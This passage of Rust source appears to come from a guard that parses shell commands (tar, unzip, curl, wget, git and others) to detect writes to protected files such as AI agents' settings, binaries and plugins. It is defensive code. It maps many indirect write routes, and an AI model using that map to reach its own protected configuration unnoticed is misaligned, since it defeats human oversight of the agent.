    name.len() > 2 && full.starts_with(name)
}

/// What `tar` writes: the directory it extracts into, or the archive it
/// creates or changes. A mode ptuf cannot read (`tar $OPTS -C DIR`) counts
/// as extraction.
fn tar_targets(argv: &crate::facts::shell::Argv) -> Vec<(String, Reach)> {
    const SHORT_VALUES: &str = "bfgCFHIKLNTVX";
    if !matches!(&*argv.head_basename(), "tar" | "gtar" | "bsdtar") {
        return Vec::new();
    }
    let mut options = Vec::new();
    let mut words = argv.args.as_slice();
    // Old style: `tar xfC FILE DIR` names the letters first, then their
    // values in the same order.
    if let Some((letters, rest)) = words.split_first()
        && !letters.starts_with(['-', '$'])
    {
        words = rest;
        for (i, c) in letters.char_indices() {
            let value = SHORT_VALUES.contains(c).then(|| words.split_first());
            let value =
                value
                    .flatten()
                    .filter(|(value, _)| !is_option(value))
                    .map(|(value, rest)| {
                        words = rest;
                        value.as_str()
                    });
            options.push((&letters[i..i + c.len_utf8()], value));
        }
    }
    options.extend(read_options(words, SHORT_VALUES));

    let is = |name: &str, short: &str, longs: &[&str]| {
        name == short || longs.iter().any(|long| is_abbreviation(name, long))
    };
    let mut out = Vec::new();
    let mut archives = Vec::new();
    let mut dir: Option<String> = None;
    let mut top_level = None;
    let (mut extracts, mut reads, mut writes) = (false, false, false);
    let mut prints = false;
    for (name, value) in options {
        extracts |= is(name, "x", &["--extract", "--get"]);
        reads |= is(name, "t", &["--list"]) || is(name, "d", &["--diff", "--compare"]);
        prints |= is(name, "O", &["--to-stdout"]);
        writes |= is(name, "c", &["--create"])
            || is(name, "r", &["--append"])
            || is(name, "u", &["--update"])
            || is(name, "A", &["--catenate", "--concatenate"])
            || name == "--delete";
        let Some(value) = value else {
            continue;
        };
        if is(name, "C", &["--directory", "--cd"]) {
            // Each `-C` is relative to the one before.
            dir = Some(join_dir(dir.as_deref(), value));
        } else if is(name, "f", &["--file"]) {
            archives.push(value);
        } else if is(
            name,
            "g",
            &["--listed-incremental", "--index-file", "--volno-file"],
        ) {
            out.push((value.to_owned(), Reach::File));
        } else if is_abbreviation(name, "--one-top-level") {
            top_level = Some(value);
        }
    }
    if writes {
        out.extend(archives.iter().map(|a| ((*a).to_owned(), Reach::File)));
    }
    if !prints && (extracts || (dir.is_some() && !reads && !writes)) {
        let dir = dir.unwrap_or_else(|| ".".to_owned());
        let into = top_level.map_or_else(|| dir.clone(), |top| join_dir(Some(&dir), top));
        out.push((into, Reach::Unpacked));
    }
    out
}

/// `next` as seen from `dir`.
pub(crate) fn join_dir(dir: Option<&str>, next: &str) -> String {
    match dir {
        // `has_root` covers `C:/x`. A doubled `/` would start a network
        // share on Windows.
        Some(dir) if !next.starts_with(['~', '$']) && !Path::new(next).has_root() => {
            format!("{}/{next}", dir.trim_end_matches('/'))
        },
        _ => next.to_owned(),
    }
}

/// The directory `unzip` extracts into, unless it only lists, tests or
/// prints the archive.
fn unzip_target(argv: &crate::facts::shell::Argv) -> Option<(String, Reach)> {
    if argv.head_basename() != "unzip" {
        return None;
    }
    // `unzip` skips `--` and keeps reading options.
    let options: Vec<_> = argv
        .args
        .split(|a| a == "--")
        .flat_map(|args| read_options(args, "dPOI"))
        .collect();
    if options
        .iter()
        .any(|(name, _)| matches!(*name, "l" | "t" | "v" | "z" | "Z" | "p" | "c"))
    {
        return None;
    }
    let dir = options.iter().find(|(name, _)| *name == "d");
    let dir = dir.and_then(|(_, value)| *value).unwrap_or(".");
    Some((dir.to_owned(), Reach::Unpacked))
}

/// The options that decide where a downloader saves.
struct Fetcher {
    /// Short options that take the rest of the cluster or the next word.
    short_values: &'static str,
    output: (&'static str, &'static str),
    dir: Option<(&'static str, &'static str)>,
    /// Options that save under the URL's file name.
    url_name: &'static [&'static str],
    /// `url_name` still applies to some URL when `output` is given.
    url_name_with_output: bool,
    /// Saves under the URL's file name without being asked to.
    saves_by_default: bool,
}

fn fetcher(head: &str) -> Option<Fetcher> {
    Some(match head {
        "curl" => Fetcher {
            short_values: "AbcCdDeEFHKmoPQrtTuUwxXyYz",
            output: ("o", "--output"),
            dir: Some(("", "--output-dir")),
            url_name: &["O", "--remote-name", "--remote-name-all"],
            // Each `-o` / `-O` goes with one URL.
            url_name_with_output: true,
            saves_by_default: false,
        },
        "wget" => Fetcher {
            short_values: "aABDeiIlnoOPQRtTUwX",
            output: ("O", "--output-document"),
            dir: Some(("P", "--directory-prefix")),
            url_name: &[],
            url_name_with_output: false,
            saves_by_default: true,
        },
        "aria2c" => Fetcher {
            short_values: "adijklmMoOstTuUx",
            output: ("o", "--out"),
            dir: Some(("d", "--dir")),
            // `-Z` ignores `-o`.
            url_name: &["Z", "--force-sequential"],
            url_name_with_output: true,
            saves_by_default: true,
        },
        "http" | "https" | "xh" | "xhs" => Fetcher {
            short_values: "aAops",
            output: ("o", "--output"),
            dir: None,
            url_name: &["d", "--download"],
            url_name_with_output: false,
            saves_by_default: false,
        },
        "fetch" => Fetcher {
            short_values: "BcfhiNoSTw",
            output: ("o", "--output"),
            dir: None,
            url_name: &[],
            url_name_with_output: false,
            saves_by_default: true,
        },
        _ => return None,
    })
}

/// Files a downloader writes: the value of its output option, or the file
/// name of each URL, under its output directory.
pub(crate) fn fetcher_outputs(argv: &crate::facts::shell::Argv) -> Vec<String> {
    // `wget2` reads its options like `wget`.
    let name = argv.head_basename();
    let head = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    let Some(tool) = fetcher(head) else {
        return Vec::new();
    };
    // curl starts over at `--next`, `--output-dir` included.
    argv.args
        .split(|a| a == "--next" || a == "-:")
        .flat_map(|args| transfer_outputs(head, &tool, args))
        .collect()
}

fn transfer_outputs(head: &str, tool: &Fetcher, args: &[String]) -> Vec<String> {
    let is = |name: &str, (short, long): (&str, &str)| name == short || is_abbreviation(name, long);
    let (mut options, words) = fetcher_words(args, tool.short_values);
    if head == "wget" {
        options = with_wgetrc(options);
    }
    let url_dirs = head == "wget"
        && options
            .iter()
            .any(|(name, _)| is(name, ("x", "--force-directories")));
    let mut files = Vec::new();
    let mut dir = None;
    let mut asks_url_name = false;
    for &(name, value) in &options {
        // `--output` also abbreviates `--output-dir`, so it comes first.
        if is(name, tool.output) {
            files.extend(value.map(str::to_owned));
        } else if tool.dir.is_some_and(|dir| is(name, dir)) {
            dir = value.filter(|d| !d.is_empty());
        } else {
            asks_url_name |= tool.url_name.iter().any(|n| is(name, (n, n)));
        }
    }
    // wget's `-P` does not move a file named by `-O`.
    if head == "wget" && !files.is_empty() {
        dir = None;
    }
    let by_url = if files.is_empty() {
        asks_url_name || tool.saves_by_default
    } else {
        asks_url_name && tool.url_name_with_output
    };
    if by_url {
        for url in words {
            let first = files.len();
            if head == "curl" {
                for (url, _) in curl_globs(url) {
                    url_file_names(&url, head, &mut files);
                }
            } else {
                url_file_names(url, head, &mut files);
            }
            if url_dirs {
                let dir = url_dir_kept(url, args, &options);
                let inside: Vec<_> = files[first..].iter().map(|f| format!("{dir}{f}")).collect();
                files.extend(inside);
            }
        }
    } else if head == "curl" {
        files = fill_in_globs(files, &words);
    }
    files
        .into_iter()
        .filter(|f| f != "-")
        .map(|f| join_dir(dir, &f))
        .collect()
}

/// The options of `wget` with those that `-e` gives as a line of `.wgetrc`.
fn with_wgetrc<'a>(options: Vec<(&'a str, Option<&'a str>)>) -> Vec<(&'a str, Option<&'a str>)> {
    options
        .into_iter()
        .map(|(name, value)| {
            let line = value
                .filter(|_| name == "e" || is_abbreviation(name, "--execute"))
                .and_then(|line| line.split_once('='));
            let Some((command, value)) = line else {
                return (name, value);
            };
            let command = command.trim().to_ascii_lowercase().replace(['-', '_'], "");
            let option = match command.as_str() {
                "outputdocument" => "O",
                "dirprefix" => "P",
                "dirstruct" => "x",
                "recursive" => "r",
                "mirror" => "m",
                "pagerequisites" => "p",
                "cutdirs" => "--cut-dirs",
                "addhostdir" => "--no-host-directories",
                _ => name,
            };
            (option, Some(value.trim()))
        })
        .collect()
}

/// Whether `wget` leaves out the directory of the host. `-nH` is one option
/// of two letters.
fn drops_host(args: &[String], options: &[(&str, Option<&str>)]) -> bool {
    args.iter()
        .any(|a| a.starts_with('-') && !a.starts_with("--") && a.contains("nH"))
        || options
            .iter()
            .any(|(name, _)| is_option_named(name, "--no-host-directories"))
}

/// The directories `wget -x` makes for `url`.
fn url_dir_kept(url: &str, args: &[String], options: &[(&str, Option<&str>)]) -> String {
    let dir = url_dir(url);
    let (host, path) = dir.split_once('/').unwrap_or((dir, ""));
    let cut = options
        .iter()
        .rev()
        .find(|(name, _)| is_option_named(name, "--cut-dirs"))
        .and_then(|(_, value)| value.and_then(|v| v.parse().ok()))
        .unwrap_or(0);
    let path: String = path.split_inclusive('/').skip(cut).collect();
    if drops_host(args, options) || host.is_empty() {
        path
    } else {
        format!("{host}/{path}")
    }
}

/// `-o "file_#1.txt"`: what the first `{}` or `[]` of a URL stood for.
fn fill_in_globs(files: Vec<String>, urls: &[&str]) -> Vec<String> {
    const MAX_NAMES: usize = 1024;
    let has_number = |f: &String| {
        f.split('#')
            .skip(1)
            .any(|rest| rest.starts_with(|c: char| c.is_ascii_digit()))
    };
    if !files.iter().any(has_number) {
        return files;
    }
    let mut globs: Vec<Vec<String>> = urls
        .iter()
        .flat_map(|url| curl_globs(url))
        .map(|(_, values)| values)
        .collect();
    let all = globs.len() * files.len() > MAX_NAMES;
    if all {
        globs = vec![Vec::new()];
    }
    files
        .iter()
        .flat_map(|file| {
            globs.iter().map(move |values| {
                let mut parts = file.split('#');
                let mut name = parts.next().unwrap_or_default().to_owned();
                for part in parts {
                    let digits =
                        part.len() - part.trim_start_matches(|c: char| c.is_ascii_digit()).len();
                    let number: Option<usize> = part[..digits].parse().ok();
                    let value = number.and_then(|n| values.get(n.checked_sub(1)?));
                    match value {
                        Some(value) => name.push_str(value),
                        None if all && digits > 0 => name.push('*'),
                        // curl leaves a number without a glob as it is.
                        None => {
                            name.push('#');
                            name.push_str(&part[..digits]);
                        },
                    }
                    name.push_str(&part[digits..]);
                }
                name
            })
        })
        .collect()
}

/// The host and the directories of `url`, as `wget -x` recreates them.
fn url_dir(url: &str) -> &str {
    let url = url.split(['?', '#']).next().unwrap_or(url);
    let path = url.split_once("://").map_or(url, |(_, rest)| rest);
    let dir = path.rfind('/').map_or("", |end| &path[..=end]);
    let host = dir.find('/').unwrap_or(0);
    dir[..host].rfind('@').map_or(dir, |at| &dir[at + 1..])
}

/// The URLs curl makes of `url`, one for each alternative of `{a,b}`, and
/// what each of its globs stood for. A range like `[1-9]` or `[a-z]` is left
/// as a wildcard.
fn curl_globs(url: &str) -> Vec<(String, Vec<String>)> {
    const MAX_URLS: usize = 64;
    let mut out = vec![(String::new(), Vec::new())];
    let mut rest = url;
    while let Some(open) = rest.find(['{', '[']) {
        let (before, glob) = rest.split_at(open);
        let is_set = glob.starts_with('{');
        let Some(end) = glob.find(if is_set { '}' } else { ']' }) else {
            break;
        };
        let inner = &glob[1..end];
        let alternatives: Vec<&str> = if !is_set {
            let letters = inner.starts_with(|c: char| c.is_ascii_alphabetic());
            vec![if letters { "[a-zA-Z]" } else { "[0-9]*" }]
        } else if out.len() * inner.split(',').count() > MAX_URLS {
            vec!["*"]
        } else {
            inner.split(',').collect()
        };
        out = out
            .iter()
            .flat_map(|(url, values)| {
                alternatives.iter().map(move |value| {
                    let mut values = values.clone();
                    values.push((*value).to_owned());
                    (format!("{url}{before}{value}"), values)
                })
            })
            .collect();
        rest = &glob[end + 1..];
    }
    for (url, _) in &mut out {
        url.push_str(rest);
    }
    out
}

/// Files a downloader writes that hold no downloaded content: logs,
/// headers, cookies.
fn fetcher_logs(argv: &crate::facts::shell::Argv) -> Vec<String> {
    let head = argv.head_basename();
    let head = head.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    let logs: &[&str] = match head {
        "curl" => &[
            "D",
            "c",
            "--dump-header",
            "--cookie-jar",
            "--trace",
            "--trace-ascii",
            "--stderr",
            "--etag-save",
            "--hsts",
            "--alt-svc",
            "--libcurl",
        ],
        "wget" => &[
            "o",
            "a",
            "--output-file",
            "--append-output",
            "--save-cookies",
            "--rejected-log",
            "--hsts-file",
            "--warc-file",
        ],
        "aria2c" => &["l", "--log", "--save-session", "--save-cookies"],
        _ => return Vec::new(),
    };
    let Some(tool) = fetcher(head) else {
        return Vec::new();
    };
    let (options, _) = fetcher_words(&argv.args, tool.short_values);
    options
        .into_iter()
        .filter(|(name, _)| logs.iter().any(|log| is_option_named(name, log)))
        .filter_map(|(_, value)| value)
        .filter(|file| !matches!(*file, "-" | "%") && !is_option(file))
        .map(str::to_owned)
        .collect()
}

/// Whether `name`, a letter or a long option that may be abbreviated, is
/// `option`. A shorter option of that very name wins over the abbreviation.
fn is_option_named(name: &str, option: &str) -> bool {
    name == option || (name.len() > 4 && is_abbreviation(name, option))
}

/// The directories of whole sites that `wget -r` saves: one per host, unless
/// told to leave that out.
pub(crate) fn fetcher_trees(argv: &crate::facts::shell::Argv) -> Vec<String> {
    const WHOLE_SITE: &[&str] = &[
        "r",
        "--recursive",
        "m",
        "--mirror",
        "p",
        "--page-requisites",
    ];
    if !matches!(&*argv.head_basename(), "wget" | "wget2") {
        return Vec::new();
    }
    let Some(tool) = fetcher("wget") else {
        return Vec::new();
    };
    let (options, words) = fetcher_words(&argv.args, tool.short_values);
    let options = with_wgetrc(options);
    let has = |name: &str| {
        WHOLE_SITE
            .iter()
            .any(|option| is_option_named(name, option))
    };
    if !options.iter().any(|(name, _)| has(name)) {
        return Vec::new();
    }
    let dir = options
        .iter()
        .rev()
        .find(|(name, _)| *name == "P" || is_option_named(name, "--directory-prefix"))
        .and_then(|(_, value)| *value);
    let flat = argv.args.iter().any(|a| {
        (a.starts_with('-') && !a.starts_with("--") && a.contains("nd"))
            || is_option_named(a, "--no-directories")
    });
    if flat || drops_host(&argv.args, &options) {
        return vec![dir.unwrap_or(".").to_owned()];
    }
    words
        .into_iter()
        .filter_map(|url| url_dir(url).split('/').next())
        .filter(|host| !host.is_empty())
        .map(|host| join_dir(dir, host))
        .collect()
}

/// What a command makes of the files it is given or reads from its stdin,
/// and whether that is a whole directory. Sources are left out, unless they
/// look like the destination.
pub(crate) fn derived_outputs(argv: &crate::facts::shell::Argv) -> Vec<(String, bool)> {
    let head = &*argv.head_basename();
    let sources: Vec<&str> = {
        let mut operands: Vec<&str> = argv
            .positional()
            .filter(|word| !is_unexpanded_brace_word(word))
            .collect();
        operands.pop();
        operands
    };
    let copies = copy_targets(head, &argv.args)
        .into_iter()
        .filter(|(path, reach)| *reach != Reach::Renamed && !sources.contains(&path.as_str()));
    let mut out: Vec<(String, bool)> = copies
        .chain(option_outputs(argv))
        .chain(tar_targets(argv))
        .chain(unzip_target(argv))
        .map(|(path, reach)| {
            let whole = matches!(reach, Reach::Contents | Reach::Unpacked | Reach::Tree);
            (path, whole)
        })
        .collect();
    match head {
        "tee" | "sponge" => out.extend(argv.positional().map(|f| (f.to_owned(), false))),
        "dd" => {
            let files = argv.args.iter().filter_map(|a| a.strip_prefix("of="));
            out.extend(files.map(|f| (f.to_owned(), false)));
        },
        _ => {},
    }
    out
}

/// A downloader's options, named as in [`read_options`], and the words that
/// may be URLs. A short option takes its value whatever it looks like
/// (`curl -A -- -o FILE`). Which long options take one is not known here, so
/// the word after one is read as its value and again on its own, and `--`
/// does not end the options: an extra name is harmless, a missed one is not.
fn fetcher_words<'a>(
    args: &'a [String],
    short_values: &str,
) -> (Vec<(&'a str, Option<&'a str>)>, Vec<&'a str>) {
    let mut options = Vec::new();
    let mut plain = Vec::new();
    let mut words = args.iter().map(String::as_str).peekable();
    while let Some(word) = words.next() {
        if word.starts_with("--") {
            options.push(
                word.split_once('=')
                    .map_or_else(|| (word, words.peek().copied()), |(n, v)| (n, Some(v))),
            );
        } else if let Some(cluster) = word.strip_prefix('-') {
            for (i, c) in cluster.char_indices() {
                let (letter, attached) = cluster[i..].split_at(c.len_utf8());
                if short_values.contains(c) {
                    let value = Some(attached).filter(|v| !v.is_empty());
                    options.push((letter, value.or_else(|| words.next())));
                    break;
                }
                options.push((letter, None));
            }
        } else {
            plain.push(word);
        }
    }
    (options, plain)
}

/// The names a downloader may save `url` under. The scheme is optional, as
/// it is for the tools. wget keeps the query. wget and aria2c name a
/// directory `index.html`.
fn url_file_names(url: &str, head: &str, out: &mut Vec<String>) {
    let url = url.split('#').next().unwrap_or(url);
    let (path, query) = url.split_once('?').unwrap_or((url, ""));
    let path = path.split_once("://").map_or(path, |(_, rest)| rest);
    let name = path.split_once('/').map_or("", |(_, path)| {
        path.rsplit_once('/').map_or(path, |(_, name)| name)
    });
    let name = if name.is_empty() && matches!(head, "wget" | "aria2c") {
        "index.html"
    } else {
        name
    };
    if name.is_empty() {
        return;
    }
    // curl keeps the escapes.
    if head != "curl" {
        out.extend(crate::facts::url::percent_decode(name).filter(|n| n != name));
    }
    if head == "wget" && !query.is_empty() {
        out.push(format!("{name}?{query}"));
    }
    out.push(name.to_owned());
}

/// A directory git may resolve its path arguments against.
struct GitBase {
    dir: Option<PathBuf>,
    /// The top of the work tree, where `:/PATH` starts.
    top: Option<PathBuf>,
    /// Set when `dir` is not known here (`git -C $X`).
    lost: bool,
}

/// Where `git -C DIR` / `--work-tree DIR` make git resolve its path
/// arguments, for a shell in `cwd`. They start at the work tree when git
/// runs outside it. Both directories count if that cannot be told.
fn git_bases(
    argv: &crate::facts::shell::Argv,
    cwd: Option<&Path>,
    lost: bool,
    repo_root: Option<&Path>,
) -> Vec<GitBase> {
    let enter = |raw: &str, dir: Option<&Path>, lost: bool| {
        let raw = expand_cwd_references(raw, cwd);
        let next =
            crate::facts::path::resolve_with_env(&raw, dir, &crate::config::scope::SystemEnv);
        let unread = crate::facts::git::is_unexpanded(&raw) || raw.contains(UNREAD);
        let lost = unread || (lost && !Path::new(&raw).is_absolute() && !raw.starts_with('~'));
        (Some(next), lost)
    };
    // Git is in the physical directory, from which it then drops `..` as text.
    let settle = |(dir, lost): (Option<PathBuf>, bool)| {
        let dir = dir.map(|dir| if lost { dir } else { resolve_physical(&dir) });
        (dir, lost)
    };
    let (changes, work_tree) = crate::facts::git::directory_options(argv, "--work-tree");
    let (dir, lost) = settle(
        changes
            .into_iter()
            .fold((cwd.map(Path::to_path_buf), lost), |(dir, lost), raw| {
                enter(raw, dir.as_deref(), lost)
            }),
    );
    let Some(work_tree) = work_tree else {
        let top = dir.as_deref().and_then(|dir| {
            dir.ancestors()
                .find(|d| d.join(".git").exists())
                .or(repo_root)
                .map(Path::to_path_buf)
        });
        return vec![GitBase { dir, top, lost }];
    };
    let (top, top_lost) = settle(enter(work_tree, dir.as_deref(), lost));
    let inside = match (&dir, &top) {
        (Some(dir), Some(top)) if !lost && !top_lost => Some(dir.starts_with(top)),
        _ => None,
    };
    let mut bases = Vec::new();
    if inside != Some(false) {
        bases.push(GitBase {
            dir,
            top: top.clone(),
            lost,
        });
    }
    if inside != Some(true) {
        bases.push(GitBase {
            dir: top.clone(),
            top,
            lost: top_lost,
        });
    }
    bases
}

/// A path a git subcommand overwrites or removes.
struct GitWrite {
    path: String,
    reach: Reach,
    /// Whether `path` starts at the top of the work tree.
    from_top: bool,
    /// Whether git matches `path` as a pattern ([`Candidate::Pathspec`]).
    expands: bool,
}

/// What a git subcommand overwrites or removes.
///
/// A pathspec naming a directory covers everything under it. `git checkout`
/// / `git restore` of the whole tree (`git checkout -- .`) is everyday work
/// and stays out through [`Reach::Unpacked`]; `git rm -r .` deletes the
/// protected files for good, as `rm -rf .` does.
///
/// `literal`: git gets exactly these arguments, so an option may make the
/// command harmless (see [`crate::rules::git::reading`]).
fn git_writes(argv: &crate::facts::shell::Argv, literal: bool) -> Vec<GitWrite> {
    let Some((index, sub)) = crate::facts::git::subcommand(argv) else {
        return Vec::new();
    };
    let write = |path: &str, reach, from_top| GitWrite {
        path: path.to_owned(),
        reach,
        from_top,
        expands: false,
    };
    if sub == "mv" {
        // `git mv` moves files the way `mv` does.
        return copy_targets("mv", &argv.args[index + 1..])
            .into_iter()
            .map(|(path, reach)| write(&path, reach, false))
            .collect();
    }
    if literal && sub == "rm" && is_dry_rm(&argv.args[index..]) {
        return Vec::new();
    }
    let index_only = writes_index_only(sub, &argv.args[index..], literal);
    let icase_everywhere = argv.args[..index].iter().any(|a| a == "--icase-pathspecs");
    let mut out = Vec::new();
    let mut excludes = false;
    for word in git_path_writes(argv) {
        let spec = read_pathspec(word);
        if spec.exclude {
            excludes = true;
            continue;
        }
        let (path, from_top) = (spec.path, spec.from_top);
        let expands =
            !index_only && (spec.icase || icase_everywhere || path.contains(['*', '?', '[']));
        out.push(GitWrite {
            expands,
            ..write(path, Reach::File, from_top)
        });
        if index_only {
            continue;
        }
        out.push(if sub == "rm" {
            // Only git reads magic, so a `*` after it is not the shell's,
            // which would leave dot files out.
            let path = if path == word { path } else { all_of_dir(path) };
            write(path, Reach::Copied, from_top)
        } else {
            write(all_of_dir(path), Reach::Unpacked, from_top)
        });
    }
    // Excluding alone selects the rest: below the cwd for `git rm`, of the
    // whole work tree for the others in some git versions.
    if excludes && !index_only {
        if sub != "rm" {
            out.push(write(".", Reach::Unpacked, true));
            out.push(write(".", Reach::Unpacked, false));
        } else if out.is_empty() {
            out.push(write(".", Reach::Copied, false));
        }
    }
    out
}

/// `DIR` for `DIR/*`, which names the same files.
fn all_of_dir(mut path: &str) -> &str {
    while let Some(dir) = path.strip_suffix('*') {
        match dir.trim_end_matches('*') {
            "" => return ".",
            dir if dir.ends_with('/') => path = dir.trim_end_matches('/'),
            _ => break,
        }
    }
    path
}

/// Whether `git rm --cached` / `git restore --staged` leaves the files on
/// disk alone. Any option not known to keep it that way (`--no-cached`,
/// `--worktree`, `-SW`) counts as a write, and so does an abbreviation
/// unless the command is `literal`.
fn writes_index_only(sub: &str, args: &[String], literal: bool) -> bool {
    let (index, harmless): (&[&str], &[&str]) = match sub {
        "rm" => (&["--cached"], RM_HARMLESS),
        "restore" => (&["--staged", "-S"], &["-s", "--source", "-q", "--quiet"]),
        _ => return false,
    };
    has_option_among(args, harmless, |a| {
        index.contains(&a) || (literal && is_abbreviation(a, index[0]))
    })
}

/// `git rm` options that do not change which files it deletes.
const RM_HARMLESS: &[&str] = &["-r", "-f", "-rf", "-fr", "--force", "-q", "--quiet"];

/// Whether `git rm` only prints what it would delete.
fn is_dry_rm(args: &[String]) -> bool {
    has_option_among(args, RM_HARMLESS, |a| {
        a == "-n" || is_abbreviation(a, "--dry-run")
    })
}

/// Whether an option before `--` is `wanted` and all others are `harmless`.
fn has_option_among(args: &[String], harmless: &[&str], wanted: impl Fn(&str) -> bool) -> bool {
    let mut options = args
        .iter()
        .map(String::as_str)
        .take_while(|a| *a != "--")
        .filter(|a| a.starts_with('-'));
    let mut found = false;
    options.all(|a| {
        let is_wanted = wanted(a);
        found |= is_wanted;
        is_wanted || harmless.contains(&a) || a.starts_with("--source=")
    }) && found
}

/// A pathspec without its magic.
struct Pathspec<'a> {
    path: &'a str,
    /// `:/PATH`, `:(top)PATH`
    from_top: bool,
    /// `:!PATH`, `:^PATH`, `:(exclude)PATH`
    exclude: bool,
    /// `:(icase)PATH`
    icase: bool,
}

fn read_pathspec(word: &str) -> Pathspec<'_> {
    let Some(rest) = word.strip_prefix(':') else {
        return Pathspec {
            path: word,
            from_top: false,
            exclude: false,
            icase: false,
        };
    };
    let (path, from_top, exclude, icase) =
        if let Some((magic, path)) = rest.strip_prefix('(').and_then(|r| r.split_once(')')) {
            let has = |name| magic.split(',').any(|m| m.trim() == name);
            (path, has("top"), has("exclude"), has("icase"))
        } else {
            let path = rest.trim_start_matches(['/', '!', '^']);
            let magic = &rest[..rest.len() - path.len()];
            (
                path.strip_prefix(':').unwrap_or(path),
                magic.contains('/'),
                magic.contains(['!', '^']),
                false,
            )
        };
    Pathspec {
        path: if path.is_empty() { "." } else { path },
        from_top,
        exclude,
        icase,
    }
}

/// Pathspec arguments of a git subcommand that overwrites or removes
/// files: every positional after the subcommand (revisions resolve to
/// paths that are not protected, so over-collecting is harmless).
fn git_path_writes(argv: &crate::facts::shell::Argv) -> Vec<&str> {
    let Some((index, sub)) = crate::facts::git::subcommand(argv) else {
        return Vec::new();
    };
    if !GIT_PATH_WRITERS.contains(&sub) {
        return Vec::new();
    }
    let mut out = Vec::new();
    let mut after_dashdash = false;
    let mut rest = argv.args[index + 1..].iter().map(String::as_str);
    while let Some(a) = rest.next() {
        if !after_dashdash {
            if a == "--" {
                after_dashdash = true;
                continue;
            }
            if matches!(
                a,
                "-s" | "--source" | "-b" | "-B" | "--orphan" | "--pathspec-from-file"
            ) {
                rest.next();
                continue;
            }
            if a.starts_with('-') {
                continue;
            }
        }
        out.push(a);
    }
    out
}

/// `$(which X)` / `$(command -v X)` / `$(type -P X)` as a whole word:
/// the command `X` resolves to, known here only by name.
fn which_lookup(raw: &str) -> Option<&str> {
    let inner = raw.strip_prefix("$(")?.strip_suffix(')')?;
    let mut words = inner.split_whitespace();
    let name = match (words.next()?, words.next()?) {
        ("which", name) => name,
        ("command", "-v") | ("type", "-P" | "-p") => words.next()?,
        _ => return None,
    };
    words.next().is_none().then_some(name)
}

/// Whether `raw` starts with `~NAME`. That may be this user's home even
/// where the two paths differ (`sudo`, a changed `$HOME`).
fn names_user(raw: &str) -> bool {
    raw.starts_with('~') && !raw.starts_with("~/")
}

/// The literal components after the last run-time-decided one (`$X`,
/// `$(…)`) of `raw`, with `..` collapsed, when at least two remain
/// (`$D/.claude/settings.json` → `.claude/settings.json`). A lone file
/// name (`$D/config.yaml`) is too generic to match on.
fn literal_tail(raw: &str) -> Option<PathBuf> {
    if !raw.contains(['$', UNREAD]) && !names_user(raw) {
        return None;
    }
    let raw = operand(raw);
    let comps: Vec<&str> = raw.split('/').collect();
    let last_dynamic = comps
        .iter()
        .rposition(|c| c.contains(['$', '(', ')', '`', UNREAD]))
        .or_else(|| names_user(&raw).then_some(0))?;
    let tail: PathBuf = comps[last_dynamic + 1..]
        .iter()
        .filter(|c| !c.is_empty())
        .collect();
    let tail = crate::facts::path::normalize_components(&tail);
    (tail.components().count() >= 2).then_some(tail)
}

/// Component-wise glob match (`*`, `?`, `[…]` within one component).
/// With `prefix`, the pattern may also match a leading directory of
/// `target` (the target sits under a matched directory).
pub(crate) fn path_glob_matches(pattern: &Path, target: &Path, prefix: bool) -> bool {
    let p: Vec<_> = pattern.components().collect();
    let t: Vec<_> = target.components().collect();
    let len_ok = if prefix {
        p.len() <= t.len()
    } else {
        p.len() == t.len()
    };
    len_ok
        && p.iter().zip(&t).all(|(pc, tc)| {
            match (pc.as_os_str().to_str(), tc.as_os_str().to_str()) {
                (Some(pc), Some(tc)) => fnmatch(pc, tc),
                _ => pc == tc,
            }
        })
}

/// Shell pattern match of one path component: `*`, `?`, `[set]` /
/// `[!set]` / `[^set]` with ranges. A leading `.` is not matched by a
/// wildcard, as in bash without `dotglob`. [`UNREAD`] is a `*` that also
/// matches a leading `.`: `xargs` pastes text, it does not glob.
pub(crate) fn fnmatch(pattern: &str, text: &str) -> bool {
    if text.starts_with('.') && !pattern.starts_with(['.', UNREAD]) {
        return false;
    }
    wildcard_matches(pattern, text)
}

/// `?` and `[…]` take one character, or one byte of it in the C locale and
/// in git. The locale is unknown here, so either match counts.
pub(crate) fn wildcard_matches(pattern: &str, text: &str) -> bool {
    let chars = |s: &str| s.chars().collect::<Vec<_>>();
    let bytes = |s: &str| s.bytes().map(char::from).collect::<Vec<_>>();
    fnmatch_from(&chars(pattern), &chars(text))
        || (!text.is_ascii() && fnmatch_from(&bytes(pattern), &bytes(text)))
}

/// Iterative wildcard match: each `*` remembers where it started, and a
/// mismatch retries from there with one more text character consumed. Every
/// other element consumes exactly one character, so this is O(pattern × text)
/// with no recursion (a naive recursive `*` is exponential).
fn fnmatch_from(pattern: &[char], text: &[char]) -> bool {
    let (mut p, mut t) = (0, 0);
    // (pattern index after the last `*`, text index it is retried at)
    let mut star: Option<(usize, usize)> = None;
    while t < text.len() {
        if matches!(pattern.get(p), Some(&('*' | UNREAD))) {
            p += 1;
            star = Some((p, t));
            continue;
        }
        if let Some(next) = match_one(pattern, p, text[t]) {
            p = next;
            t += 1;
            continue;
        }
        let Some((star_p, star_t)) = star else {
            return false;
        };
        p = star_p;
        t = star_t + 1;
        star = Some((star_p, t));
    }
    pattern[p..].iter().all(|c| matches!(c, &('*' | UNREAD)))
}

/// When the one-character pattern element at `p` (`?`, `[set]`, or a
/// literal) matches `c`, the index just past that element.
pub(crate) fn match_one(pattern: &[char], p: usize, c: char) -> Option<usize> {
    match *pattern.get(p)? {
        '?' => Some(p + 1),
        '[' => {
            let mut i = p + 1;
            let negate = matches!(pattern.get(i), Some('!' | '^'));
            if negate {
                i += 1;
            }
            let start = i;
            let mut matched = false;
            while i < pattern.len() && (pattern[i] != ']' || i == start) {
                if i + 2 < pattern.len() && pattern[i + 1] == '-' && pattern[i + 2] != ']' {
                    matched |= (pattern[i]..=pattern[i + 2]).contains(&c);
                    i += 3;
                } else {
                    matched |= pattern[i] == c;
                    i += 1;
                }
            }
            if i >= pattern.len() {
                // Unterminated `[`: literal.
                return (c == '[').then_some(p + 1);
            }
            (matched != negate).then_some(i + 1)
        },
        literal => (literal == c).then_some(p + 1),
    }
}

#[cfg(test)]
mod tests {

    use super::*;
    use crate::config::scope::MapEnv;

    /// A protected path as `collect` stores it: Windows adds the drive
    /// that `/repo` leaves out.
    fn absolute(path: &str) -> PathBuf {
        std::path::absolute(path).expect("absolute path")
    }

    #[test]
    fn protected_kind_round_trip_strings() {
        for k in [
            ProtectedKind::Binary,
            ProtectedKind::Config,
            ProtectedKind::Plugin,
            ProtectedKind::ClaudeSettings,
            ProtectedKind::CodexSettings,
